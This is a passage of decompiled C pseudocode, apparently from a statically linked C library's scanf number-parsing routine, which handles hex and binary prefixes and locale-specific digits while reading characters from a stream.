              uVar11 = (uint)*(undefined8 *)*local_6f8;
              _local_598 = *local_6f8;
              local_588._0_8_ = *(undefined8 *)local_6f8[1];
              iVar12 = local_6a8 - 1;
              if (iVar12 != 0) {
                bVar45 = false;
                uVar38 = uVar11;
                do {
                  if (0x2f < uVar38) goto LAB_00425e62;
                  uVar38 = uVar38 + 8;
                  bVar45 = true;
                  iVar12 = iVar12 + -1;
                } while (iVar12 != 0);
LAB_0042493d:
                local_598._0_4_ = uVar38;
                uVar11 = uVar38;
              }
LAB_00426ea2:
              if (uVar11 < 0x30) {
                plVar21 = (long *)((ulong)uVar11 + local_588._0_8_);
                local_598._0_4_ = uVar11 + 8;
              }
              else {
LAB_00425e92:
                plVar21 = plStack_590;
                plStack_590 = plStack_590 + 1;
              }
LAB_00423c41:
              *(undefined8 *)*plVar21 = uVar16;
            }
LAB_00423c47:
            local_68c = local_68c + 1;
          }
        }
        uVar15 = 0;
        pppppppuVar42 = local_670;
LAB_00422471:
        ppcVar43 = local_660;
        pppppppuVar41 = local_668;
        plVar21 = local_680;
        pppppppuVar30 = local_698;
        bVar8 = *(byte *)local_658;
        pppppppuVar39 = pppppppuVar42;
        if (bVar8 == 0) goto code_r0x00422485;
        goto LAB_004223e7;
      }
    }
  }
  else {
LAB_0042396b:
    if (((uint)local_650 == 0x30) && (bVar45)) {
      uVar38 = uVar38 - (0 < (int)uVar38);
      ppppppuVar17 = pppppppuVar31[1];
      if (ppppppuVar17 < pppppppuVar31[2]) {
        pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
        local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
LAB_004239aa:
        pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
      }
      else {
        local_688 = (uint *******)CONCAT44(local_688._4_4_,(int)uVar15);
        local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
        *(undefined8 *)(puVar34 + -8) = 0x425c43;
        local_678 = pppppppuVar42;
        iVar12 = FUN_00430d40(pppppppuVar31);
        local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
        uVar15 = (ulong)local_688 & 0xffffffff;
        pppppppuVar42 = local_678;
        uVar38 = (uint)local_670;
        if (iVar12 != -1) goto LAB_004239aa;
        local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
      }
      pppppppuVar30 = local_468;
      iVar13 = (int)uVar15;
      uVar16 = local_478._0_8_;
      uVar6 = local_478._8_8_;
      pppppppuVar39 = (uint *******)local_478._0_8_;
      if (uVar38 == 0) {
LAB_004239da:
        if (iVar13 != 0) {
LAB_00424720:
          if (local_478._8_8_ == local_478._0_8_) {
            if ((uint *******)local_478._8_8_ != (uint *******)0x0) {
              local_688 = (uint *******)CONCAT44(local_688._4_4_,iVar13);
              local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
              *(undefined8 *)(puVar34 + -8) = 0x427a8c;
              local_678 = pppppppuVar42;
              cVar9 = FUN_0043e330(&local_468);
              uVar15 = (ulong)local_688 & 0xffffffff;
              if (cVar9 == '\0') {
                local_478 = (undefined1  [16])0x0;
                pppppppuVar42 = local_678;
                uVar38 = (uint)local_670;
              }
              else {
LAB_00427907:
                pbVar18 = (byte *)((uVar6 - (long)pppppppuVar30) + (long)local_468);
                local_478._8_8_ = (byte *)(local_460 + (long)local_468);
                local_478._0_8_ = pbVar18 + 1;
                *pbVar18 = 0x30;
                pppppppuVar42 = local_678;
                uVar38 = (uint)local_670;
              }
            }
          }
          else {
            local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
            *(byte *)uVar16 = 0x30;
          }
          goto LAB_00424748;
        }
        if (local_478._0_8_ == local_478._8_8_) {
          if ((uint *******)local_478._0_8_ != (uint *******)0x0) {
            local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
            *(undefined8 *)(puVar34 + -8) = 0x4278eb;
            local_678 = pppppppuVar42;
            cVar9 = FUN_0043e330(&local_468);
            uVar15 = 8;
            if (cVar9 != '\0') goto LAB_00427907;
            local_478 = (undefined1  [16])0x0;
            pppppppuVar42 = local_678;
            uVar38 = (uint)local_670;
            goto LAB_00424752;
          }
          uVar15 = 8;
          bVar45 = uVar38 != 0 && (uint)local_650 != -1;
        }
        else {
          local_478._0_8_ = local_478._0_8_ + 1;
          uVar15 = 8;
          *(byte *)uVar16 = 0x30;
          bVar45 = uVar38 != 0 && (uint)local_650 != -1;
          pppppppuVar39 = (uint *******)local_478._0_8_;
        }
        goto LAB_00423a2a;
      }
      iVar2 = *(int *)(local_680[0xe] + ((ulong)local_650 & 0xff) * 4);
      pppppppuVar41 = local_668;
      ppcVar43 = local_660;
      iVar12 = local_68c;
      if (iVar2 == 0x78) {
        if ((uVar15 & 0xffffffef) != 0) goto LAB_00424720;
        if ((int)uVar38 < 1) {
          uVar38 = 0xffffffff;
        }
        else {
          uVar38 = uVar38 - 1;
          if (uVar38 == 0) goto switchD_00423364_default;
        }
        if ((uint)local_650 == -1) {
          uVar15 = 0x10;
          *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
          goto LAB_00423b15;
        }
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
        }
        else {
          local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
          *(undefined8 *)(puVar34 + -8) = 0x42a9a9;
          local_678 = pppppppuVar42;
          iVar12 = FUN_00430d40(pppppppuVar31);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
          pppppppuVar42 = local_678;
          uVar38 = (uint)local_670;
          if (iVar12 == -1) {
            uVar15 = 0x10;
            local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
            pppppppuVar39 = (uint *******)local_478._0_8_;
            goto LAB_00423b15;
          }
        }
        pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
        uVar15 = 0x10;
        pppppppuVar39 = (uint *******)local_478._0_8_;
        goto LAB_00423a32;
      }
      if (iVar2 != 0x62) goto LAB_004239da;
      if (iVar13 != 2) {
        if ((local_71c & 4) == 0) goto LAB_004239da;
        if (iVar13 != 0) goto LAB_00424720;
      }
      if ((int)uVar38 < 1) {
        uVar38 = 0xffffffff;
      }
      else {
        uVar38 = uVar38 - 1;
        if (uVar38 == 0) goto switchD_00423364_default;
      }
      if ((uint)local_650 != -1) {
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
        }
        else {
          local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
          *(undefined8 *)(puVar34 + -8) = 0x42b2ed;
          local_678 = pppppppuVar42;
          iVar12 = FUN_00430d40(pppppppuVar31);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
          pppppppuVar42 = local_678;
          uVar38 = (uint)local_670;
          if (iVar12 == -1) {
            uVar15 = 2;
            local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
            pppppppuVar39 = (uint *******)local_478._0_8_;
            goto LAB_00423b15;
          }
        }
        pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
        uVar15 = 2;
        pppppppuVar39 = (uint *******)local_478._0_8_;
        goto LAB_00423a32;
      }
      uVar15 = 2;
      *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
      goto LAB_00423b15;
    }
    if ((int)uVar15 != 0) {
LAB_00424748:
      if ((int)uVar15 != 10) {
LAB_00424752:
        bVar45 = uVar38 != 0 && (uint)local_650 != -1;
        pppppppuVar39 = (uint *******)local_478._0_8_;
        goto LAB_00423a2a;
      }
    }
    if ((local_690 & 0x400) != 0) {
LAB_00424e29:
      local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
      _local_598 = (undefined1  [16])0x0;
      local_588 = (undefined1  [16])0x0;
      local_578 = (undefined1  [16])0x0;
      local_568 = (undefined1  [16])0x0;
      local_558 = (undefined1  [16])0x0;
      *(undefined8 *)(puVar34 + -8) = 0x424e6a;
      local_678 = pppppppuVar42;
      local_6f0 = FUN_0045bf30("to_inpunct");
      iVar12 = *(int *)(local_6c8 + 0xd0);
      local_718 = (uint *******)local_598;
      local_728 = (uint *******)CONCAT44(local_728._4_4_,iVar12 + -1);
      pppppppuVar42 = local_678;
      uVar38 = (uint)local_670;
      if (local_6f0 != 0) {
        local_728 = (uint *******)CONCAT44(local_728._4_4_,iVar12);
        local_708 = &local_608;
        local_688 = (uint *******)CONCAT44(local_688._4_4_,(uint)local_670);
        local_6b0 = local_678;
        lVar40 = 0;
        local_6b8 = pppppppuVar31;
        local_678 = local_5e8;
        local_670 = (uint *******)local_58;
        do {
          ppppppuVar17 = *(uint *******)(local_6c8 + 0xd8 + lVar40 * 8);
          local_678[lVar40] = ppppppuVar17;
          *(undefined8 *)(puVar34 + -8) = 0x42b59d;
          uVar14 = FUN_0045bfc0((int)lVar40 + 0x30,local_6f0);
          *local_708 = 0;
          *(undefined8 *)(puVar34 + -8) = 0x42b5b9;
          local_6d0 = FUN_00455fe0(local_670,uVar14);
          if (local_6d0 == 0xffffffffffffffff) {
            local_6f0 = 0;
            pppppppuVar42 = local_6b0;
            pppppppuVar31 = local_6b8;
            uVar38 = (uint)local_688;
            goto LAB_00424eaf;
          }
          iVar13 = 0;
          ppppppuVar32 = (uint ******)0x0;
          ppppppuVar44 = ppppppuVar17;
          if (0 < iVar12) {
            do {
              iVar13 = iVar13 + 1;
              *(undefined8 *)(puVar34 + -8) = 0x42b5e3;
              lVar26 = thunk_FUN_0043ec50(ppppppuVar44);
              ppppppuVar44 = (uint ******)((long)ppppppuVar44 + lVar26 + 1);
            } while (iVar12 != iVar13);
            ppppppuVar32 = (uint ******)((long)ppppppuVar44 - (long)ppppppuVar17);
          }
          *(undefined8 *)(puVar34 + -8) = 0x42b60b;
          local_730 = ppppppuVar32;
          ppppppuVar32 = (uint ******)FUN_0043c4b0((long)ppppppuVar32 + local_6d0 + 1);
          ppppppuVar44 = local_730;
          if (ppppppuVar32 == (uint ******)0x0) {
            local_68c = -1;
            pppppppuVar42 = local_6b0;
            pppppppuVar31 = local_6b8;
            uVar38 = (uint)local_688;
            goto LAB_004253f0;
          }
          *(undefined8 *)(puVar34 + -8) = 0x42b62d;
          local_730 = ppppppuVar32;
          uVar16 = thunk_FUN_0043e7e0(ppppppuVar32,ppppppuVar17,ppppppuVar44);
          *(undefined8 *)(puVar34 + -8) = 0x42b643;
          puVar27 = (undefined1 *)thunk_FUN_0043e7e0(uVar16,local_670,local_6d0);
          *puVar27 = 0;
          local_718[lVar40] = local_730;
          lVar40 = lVar40 + 1;
        } while (lVar40 != 10);
        pppppppuVar42 = local_6b0;
        pppppppuVar31 = local_6b8;
        uVar38 = (uint)local_688;
      }
LAB_00424eaf:
      if ((uVar38 != 0) && ((uint)local_650 != 0xffffffff)) {
        local_678 = local_5e8;
        local_708 = (undefined8 *)CONCAT44(local_708._4_4_,uVar38);
        local_6d0 = local_6d0 & 0xffffffff00000000;
        uVar11 = (uint)local_650;
LAB_00424eec:
        local_650 = (uint *******)0x0;
        local_670 = local_678;
        iVar12 = 0x7fffffff;
        if (-1 < (int)(uint)local_708) {
          iVar12 = (uint)local_708;
        }
        local_688 = (uint *******)CONCAT44(local_688._4_4_,iVar12);
        do {
          pppppppuVar39 = local_670;
          if (local_6f0 == 0) {
            pppppppuVar41 = *(uint ********)(local_6c8 + 0xd8 + (long)local_650 * 8);
          }
          else {
            pppppppuVar41 = (uint *******)local_718[(long)local_650];
          }
          iVar12 = (int)local_6d0;
          *local_670 = (uint ******)pppppppuVar41;
          if (0 < (int)local_6d0) {
            local_6b0 = (uint *******)CONCAT44(local_6b0._4_4_,uVar11);
            iVar13 = 0;
            local_6b8 = pppppppuVar42;
            do {
              iVar13 = iVar13 + 1;
              *(undefined8 *)(puVar34 + -8) = 0x424f8c;
              lVar40 = thunk_FUN_0043ec50(pppppppuVar41);
              pppppppuVar41 = (uint *******)((long)pppppppuVar41 + lVar40 + 1);
              *pppppppuVar39 = (uint ******)pppppppuVar41;
            } while (iVar12 != iVar13);
            pppppppuVar42 = local_6b8;
            uVar11 = (uint)local_6b0;
          }
          iVar12 = (uint)local_688;
          pppppppuVar39 = pppppppuVar41;
          if (uVar11 == *(byte *)pppppppuVar41) {
            do {
              local_6b0 = pppppppuVar39;
              pppppppuVar28 = pppppppuVar41;
              pppppppuVar30 = (uint *******)((long)pppppppuVar28 + 1);
              if (*(byte *)((long)pppppppuVar28 + 1) == 0) goto LAB_00425521;
              if (iVar12 == 0) {
                uVar11 = 0xffffffff;
                break;
              }
              ppppppuVar17 = pppppppuVar31[1];
              if (ppppppuVar17 < pppppppuVar31[2]) {
                pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
                uVar11 = (uint)*(byte *)ppppppuVar17;
              }
              else {
                *(undefined8 *)(puVar34 + -8) = 0x42501d;
                uVar11 = FUN_00430d40(pppppppuVar31);
                if (uVar11 == 0xffffffff) {
                  local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
                  if (*(byte *)pppppppuVar30 == 0) goto LAB_00425521;
                  pppppppuVar41 = local_6b0;
                  if (local_6b0 < pppppppuVar30) goto LAB_004255cc;
                  goto LAB_00425060;
                }
              }
              pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
              iVar12 = iVar12 + -1;
              pppppppuVar41 = pppppppuVar30;
              pppppppuVar39 = local_6b0;
            } while (*(byte *)pppppppuVar30 == uVar11);
            pppppppuVar41 = local_6b0;
            if (*(byte *)pppppppuVar30 == 0) {
LAB_00425521:
              pppppppuVar39 = local_468;
              iVar13 = (uint)local_650;
              uVar14 = (int)local_6d0;
              if (0 < (int)(uint)local_708) goto LAB_00425368;
              puVar27 = (undefined1 *)local_478._8_8_;
              uVar16 = local_478._0_8_;
              uVar11 = (uint)local_650 + 0x30;
              if (local_478._8_8_ == local_478._0_8_) {
                if ((undefined1 *)local_478._8_8_ != (undefined1 *)0x0) {
                  local_650 = (uint *******)CONCAT44(local_650._4_4_,(int)local_6d0);
                  *(undefined8 *)(puVar34 + -8) = 0x427564;
                  local_670 = pppppppuVar42;
                  cVar9 = FUN_0043e330(&local_468);
                  local_728 = (uint *******)CONCAT44(local_728._4_4_,(uint)local_650);
                  uVar14 = (uint)local_650;
                  iVar12 = (uint)local_708;
                  pppppppuVar42 = local_670;
                  goto joined_r0x00427581;
                }
              }
              else {
                local_478._0_8_ = (undefined1 *)(local_478._0_8_ + 1);
                *(char *)uVar16 = (char)uVar11;
              }
              local_728 = (uint *******)CONCAT44(local_728._4_4_,(int)local_6d0);
              goto LAB_004253b3;
            }
            if (local_6b0 < pppppppuVar30) {
              if (uVar11 != 0xffffffff) {
                pppppppuVar42 = (uint *******)((long)pppppppuVar42 + -1);
                *(undefined8 *)(puVar34 + -8) = 0x4255c5;
                local_6b0 = pppppppuVar28;
                FUN_00431cd0(pppppppuVar31,uVar11 & 0xff);
                pppppppuVar28 = local_6b0;
              }
LAB_004255cc:
              pppppppuVar39 = pppppppuVar28;
              if (pppppppuVar41 < pppppppuVar28) {
                do {
                  bVar8 = *(byte *)pppppppuVar39;
                  pppppppuVar39 = (uint *******)((long)pppppppuVar39 + -1);
                  *(undefined8 *)(puVar34 + -8) = 0x4255f1;
                  FUN_00431cd0(pppppppuVar31,bVar8);
                } while (pppppppuVar39 != pppppppuVar41);
                pppppppuVar42 =
                     (uint *******)
                     ((byte *)((long)pppppppuVar42 + (long)pppppppuVar41) + -(long)pppppppuVar28);
                pppppppuVar28 = pppppppuVar41;
              }
              uVar11 = (uint)*(byte *)pppppppuVar28;
            }
          }
          else if (*(byte *)pppppppuVar41 == 0) goto LAB_00425521;
LAB_00425060:
          *(undefined8 *)(puVar34 + -8) = 0x425068;
          lVar40 = thunk_FUN_0043ec50(pppppppuVar41);
          local_650 = (uint *******)((long)local_650 + 1);
          *local_670 = (uint ******)((long)pppppppuVar41 + lVar40 + 1);
          local_670 = local_670 + 1;
        } while (local_650 != (uint *******)0xa);
        iVar12 = (int)local_6d0 + 1;
        if (iVar12 <= (int)local_728) {
          do {
            local_6b0 = (uint *******)CONCAT44(local_6b0._4_4_,iVar12);
            pppppppuVar39 = (uint *******)0x0;
            do {
              pppppppuVar41 = (uint *******)local_678[(long)pppppppuVar39];
              iVar12 = (uint)local_688;
              pppppppuVar30 = pppppppuVar41;
              if (uVar11 == *(byte *)pppppppuVar41) {
                do {
                  local_650 = pppppppuVar39;
                  local_670 = pppppppuVar30;
                  pppppppuVar33 = pppppppuVar41;
                  pppppppuVar28 = (uint *******)((long)pppppppuVar33 + 1);
                  if (*(byte *)((long)pppppppuVar33 + 1) == 0) {
                    uVar14 = SUB84(local_6b0,0);
                    pppppppuVar39 = local_650;
                    goto LAB_00425357;
                  }
                  if (iVar12 == 0) {
                    uVar11 = 0xffffffff;
                    break;
                  }
                  ppppppuVar17 = pppppppuVar31[1];
                  if (ppppppuVar17 < pppppppuVar31[2]) {
                    pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
                    uVar11 = (uint)*(byte *)ppppppuVar17;
                  }
                  else {
                    *(undefined8 *)(puVar34 + -8) = 0x42516b;
                    uVar11 = FUN_00430d40(pppppppuVar31);
                    if (uVar11 == 0xffffffff) {
                      uVar11 = 0xffffffff;
                      local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
                      if (*(byte *)pppppppuVar28 == 0) goto LAB_00427517;
                      pppppppuVar39 = local_650;
                      pppppppuVar41 = local_670;
                      if (local_670 < pppppppuVar28) goto LAB_004254a5;
                      goto LAB_004251c0;
                    }
                  }
                  pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
                  iVar12 = iVar12 + -1;
                  pppppppuVar41 = pppppppuVar28;
                  pppppppuVar30 = local_670;
                  pppppppuVar39 = local_650;
                } while (*(byte *)pppppppuVar28 == uVar11);
                pppppppuVar41 = local_670;
                if (*(byte *)pppppppuVar28 == 0) {
LAB_00427517:
                  uVar14 = SUB84(local_6b0,0);
                  pppppppuVar39 = local_650;
LAB_00425357:
                  iVar13 = (int)pppppppuVar39;
                  if (0 < (int)(uint)local_708) goto LAB_00425368;
                  uVar11 = (int)pppppppuVar39 + 0x30;
                  uVar16 = local_478._0_8_;
                  if (local_478._0_8_ != local_478._8_8_) {
                    local_6d0 = CONCAT44(local_6d0._4_4_,uVar14);
                    local_478._0_8_ = (undefined1 *)(local_478._0_8_ + 1);
                    *(char *)uVar16 = (char)uVar11;
                    goto LAB_0042569b;
                  }
                  iVar12 = (uint)local_708;
                  if ((undefined1 *)local_478._8_8_ == (undefined1 *)0x0) goto LAB_004274fe;
                  local_728 = (uint *******)CONCAT44(local_728._4_4_,uVar14);
                  puVar27 = (undefined1 *)local_478._8_8_;
                  goto LAB_00425878;
                }
                pppppppuVar39 = local_650;
                if (local_670 < pppppppuVar28) {
                  if (uVar11 != 0xffffffff) {
                    pppppppuVar42 = (uint *******)((long)pppppppuVar42 + -1);
                    local_670 = local_650;
                    *(undefined8 *)(puVar34 + -8) = 0x425497;
                    local_650 = pppppppuVar33;
                    FUN_00431cd0(pppppppuVar31,uVar11 & 0xff);
                    pppppppuVar33 = local_650;
                    pppppppuVar39 = local_670;
                  }
LAB_004254a5:
                  local_650 = pppppppuVar33;
                  if (pppppppuVar41 < pppppppuVar33) {
                    do {
                      bVar8 = *(byte *)pppppppuVar33;
                      pppppppuVar33 = (uint *******)((long)pppppppuVar33 + -1);
                      *(undefined8 *)(puVar34 + -8) = 0x4254cf;
                      FUN_00431cd0(pppppppuVar31,bVar8);
                    } while (pppppppuVar41 != pppppppuVar33);
                    pppppppuVar42 =
                         (uint *******)
                         ((byte *)((long)pppppppuVar41 + (long)pppppppuVar42) + -(long)local_650);
                    pppppppuVar33 = pppppppuVar41;
                  }
                  uVar11 = (uint)*(byte *)pppppppuVar33;
                }
              }
              else if (*(byte *)pppppppuVar41 == 0) {
                uVar14 = SUB84(local_6b0,0);
                goto LAB_00425357;
              }
LAB_004251c0:
              *(undefined8 *)(puVar34 + -8) = 0x4251cf;
              local_650 = pppppppuVar39;
              lVar40 = thunk_FUN_0043ec50(pppppppuVar41);
              local_678[(long)local_650] = (uint ******)((long)pppppppuVar41 + lVar40 + 1);
              pppppppuVar39 = (uint *******)((long)local_650 + 1);
            } while (pppppppuVar39 != (uint *******)0xa);
            iVar12 = (uint)local_6b0 + 1;
          } while (iVar12 <= (int)local_728);
        }
        if ((local_690 & 0x80) != 0) {
          iVar12 = 0x7fffffff;
          if (-1 < (int)(uint)local_708) {
            iVar12 = (uint)local_688;
          }
          pppppppuVar41 = local_6c0;
          if (uVar11 == *(byte *)local_6c0) {
            local_650 = (uint *******)&local_468;
            do {
              pppppppuVar39 = pppppppuVar41;
              uVar16 = local_478._0_8_;
              if (local_478._8_8_ == local_478._0_8_) {
                if ((uint *******)local_478._8_8_ != (uint *******)0x0) {
                  local_688 = (uint *******)local_478._8_8_;
                  local_670 = local_468;
                  *(undefined8 *)(puVar34 + -8) = 0x4252f9;
                  cVar9 = FUN_0043e330(local_650);
                  if (cVar9 == '\0') {
                    local_478 = (undefined1  [16])0x0;
                  }
                  else {
                    pbVar18 = (byte *)((long)local_468 + ((long)local_688 - (long)local_670));
                    local_478._8_8_ = (byte *)(local_460 + (long)local_468);
                    local_478._0_8_ = pbVar18 + 1;
                    *pbVar18 = (byte)uVar11;
                  }
                  goto LAB_00425276;
                }
                if (*(byte *)((long)pppppppuVar39 + 1) == 0) {
                  local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
                  goto LAB_00425915;
                }
              }
              else {
                local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
                *(byte *)uVar16 = (byte)uVar11;
LAB_00425276:
                if (*(byte *)((long)pppppppuVar39 + 1) == 0) break;
              }
              pppppppuVar41 = (uint *******)((long)pppppppuVar39 + 1);
              if (iVar12 == 0) {
                local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
                if (local_478._0_8_ == 0) goto LAB_00425915;
                uVar38 = (uint)local_708;
                if (pppppppuVar41 <= local_6c0) goto LAB_004253f0;
                local_478._0_8_ = local_478._0_8_ - ((long)pppppppuVar41 - (long)local_6c0);
                goto LAB_00429745;
              }
              ppppppuVar17 = pppppppuVar31[1];
              if (ppppppuVar17 < pppppppuVar31[2]) {
                pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
                uVar11 = (uint)*(byte *)ppppppuVar17;
              }
              else {
                *(undefined8 *)(puVar34 + -8) = 0x4256c8;
                uVar11 = FUN_00430d40(pppppppuVar31);
                if (uVar11 == 0xffffffff) {
                  local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
                  goto LAB_004256ea;
                }
              }
              pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
              iVar12 = iVar12 + -1;
            } while (*(byte *)pppppppuVar41 == uVar11);
            pppppppuVar41 = (uint *******)((long)pppppppuVar39 + 1);
          }
LAB_004256ea:
          pppppppuVar39 = local_468;
          auVar7 = local_478;
          uVar16 = local_478._0_8_;
          if (local_478._0_8_ == 0) {
            local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
LAB_00425915:
            *(undefined4 *)(in_FS_OFFSET + -0x18) = 0xc;
            local_68c = -1;
            uVar38 = (uint)local_708;
          }
          else {
            puVar27 = (undefined1 *)local_478._8_8_;
            if (*(byte *)pppppppuVar41 == 0) {
              uVar14 = (int)local_6d0;
              if (0 < (int)(uint)local_708) {
                local_478._0_8_ = local_478._0_8_ + -1;
                if (local_478._0_8_ == local_478._8_8_) goto LAB_00425878;
                *(char *)(uVar16 + -1) = (char)uVar11;
                local_478 = auVar7;
                goto LAB_00425742;
              }
              local_478._0_8_ = local_478._0_8_ + -1;
              if (local_478._8_8_ == local_478._0_8_) {
                *(undefined8 *)(puVar34 + -8) = 0x427a23;
                local_650 = pppppppuVar42;
                cVar9 = FUN_0043e330(&local_468);
                uVar14 = (undefined4)local_6d0;
                iVar12 = (uint)local_708;
                pppppppuVar42 = local_650;
joined_r0x00427581:
                if (cVar9 == '\0') {
                  local_478 = (undefined1  [16])0x0;
                  goto LAB_00425751;
                }
                goto LAB_004258bb;
              }
              *(char *)(uVar16 + -1) = (char)uVar11;
              local_478 = auVar7;
              goto LAB_00425751;
            }
            local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
            uVar38 = (uint)local_708;
            if (local_6c0 < pppppppuVar41) {
              local_478._0_8_ = local_478._0_8_ - ((long)pppppppuVar41 - (long)local_6c0);
              if (uVar11 != 0xffffffff) {
                local_650 = (uint *******)((long)pppppppuVar42 + -1);
                local_670 = (uint *******)CONCAT44(local_670._4_4_,(uint)local_708);
                *(undefined8 *)(puVar34 + -8) = 0x429737;
                FUN_00431cd0(pppppppuVar31,uVar11 & 0xff);
                pppppppuVar42 = local_650;
                uVar38 = (uint)local_670;
              }
LAB_00429745:
              pppppppuVar39 = (uint *******)((long)pppppppuVar41 + -1);
              pppppppuVar30 = pppppppuVar39;
              if (local_6c0 < pppppppuVar39) {
                do {
                  local_650 = pppppppuVar30;
                  bVar8 = *(byte *)pppppppuVar39;
                  pppppppuVar39 = (uint *******)((long)pppppppuVar39 + -1);
                  *(undefined8 *)(puVar34 + -8) = 0x429776;
                  FUN_00431cd0(pppppppuVar31,bVar8);
                  pppppppuVar30 = local_650;
                } while (local_6c0 != pppppppuVar39);
                pppppppuVar39 =
                     (uint *******)
                     ((byte *)((long)local_650 + (long)local_6c0 + 1) + -(long)pppppppuVar41);
                pppppppuVar42 =
                     (uint *******)
                     ((long)pppppppuVar42 + ((long)((long)local_6c0 + 1) - (long)pppppppuVar41));
              }
              local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)pppppppuVar39);
            }
          }
          goto LAB_004253f0;
        }
        goto LAB_004253df;
      }
LAB_004253f0:
      pppppppuVar39 = local_718;
      do {
        ppppppuVar17 = *pppppppuVar39;
        pppppppuVar39 = pppppppuVar39 + 1;
        *(undefined8 *)(puVar34 + -8) = 0x425410;
        FUN_0043c9f0(ppppppuVar17);
      } while (pppppppuVar39 != local_548);
      if (local_68c == -1) goto LAB_00423c81;
LAB_00425428:
      uVar15 = 10;
      goto LAB_0042542e;
    }
    uVar15 = 10;
    bVar45 = uVar38 != 0 && (uint)local_650 != -1;
    pppppppuVar39 = (uint *******)local_478._0_8_;
LAB_00423a2a:
    if (!bVar45) goto LAB_00423b15;
LAB_00423a32:
    uVar29 = (ulong)local_650 & 0xffffffff;
    local_6b8 = (uint *******)(CONCAT44(local_6b8._4_4_,local_690) & 0xffffffff00000080);
    local_6b0 = (uint *******)&local_468;
    uVar11 = uVar38;
    if ((int)uVar15 == 0x10) goto LAB_00423ae3;
    while( true ) {
      uVar10 = (uint)uVar29;
      uVar11 = uVar38;
      if (9 < uVar10 - 0x30) break;
      if ((int)uVar15 < (int)(uVar10 - 0x2f)) goto LAB_00423b00;
      while( true ) {
        uVar14 = (undefined4)uVar15;
        iVar12 = (int)uVar29;
        if (pppppppuVar39 == (uint *******)local_478._8_8_) {
          pppppppuVar41 = (uint *******)local_478._8_8_;
          if (pppppppuVar39 == (uint *******)0x0) {
            uVar38 = uVar11 - (0 < (int)uVar11);
          }
          else {
LAB_004245e1:
            pppppppuVar30 = local_468;
            local_678 = (uint *******)CONCAT44(local_678._4_4_,uVar14);
            local_650 = (uint *******)CONCAT71(local_650._1_7_,(char)iVar12);
            *(undefined8 *)(puVar34 + -8) = 0x424610;
            local_688 = pppppppuVar31;
            local_670 = pppppppuVar41;
            cVar9 = FUN_0043e330(local_6b0);
            bVar8 = (byte)local_650;
            uVar15 = (ulong)local_678 & 0xffffffff;
            if (cVar9 == '\0') {
              local_478 = (undefined1  [16])0x0;
              pppppppuVar31 = local_688;
            }
            else {
LAB_00424635:
              pbVar18 = (byte *)((long)local_468 + ((long)local_670 - (long)pppppppuVar30));
              local_478._8_8_ = (byte *)(local_460 + (long)local_468);
              local_478._0_8_ = pbVar18 + 1;
              *pbVar18 = bVar8;
              pppppppuVar31 = local_688;
            }
LAB_00424357:
            uVar38 = uVar11 - (0 < (int)uVar11);
LAB_00424362:
            if (iVar12 == -1) {
              local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
              *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
              pppppppuVar39 = (uint *******)local_478._0_8_;
              goto LAB_00423b15;
            }
          }
        }
        else {
          local_478._0_8_ = (byte *)((long)pppppppuVar39 + 1);
          *(byte *)pppppppuVar39 = (byte)uVar29;
          uVar38 = uVar11 - (0 < (int)uVar11);
        }
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar29 = (ulong)*(byte *)ppppppuVar17;
        }
        else {
          local_670 = (uint *******)CONCAT44(local_670._4_4_,(int)uVar15);
          *(undefined8 *)(puVar34 + -8) = 0x42467c;
          local_650 = pppppppuVar31;
          uVar19 = FUN_00430d40(pppppppuVar31);
          pppppppuVar31 = local_650;
          uVar15 = (ulong)local_670 & 0xffffffff;
          uVar29 = uVar19 & 0xffffffff;
          if ((int)uVar19 == -1) {
            local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
            uVar15 = (ulong)local_670 & 0xffffffff;
            local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
            pppppppuVar39 = (uint *******)local_478._0_8_;
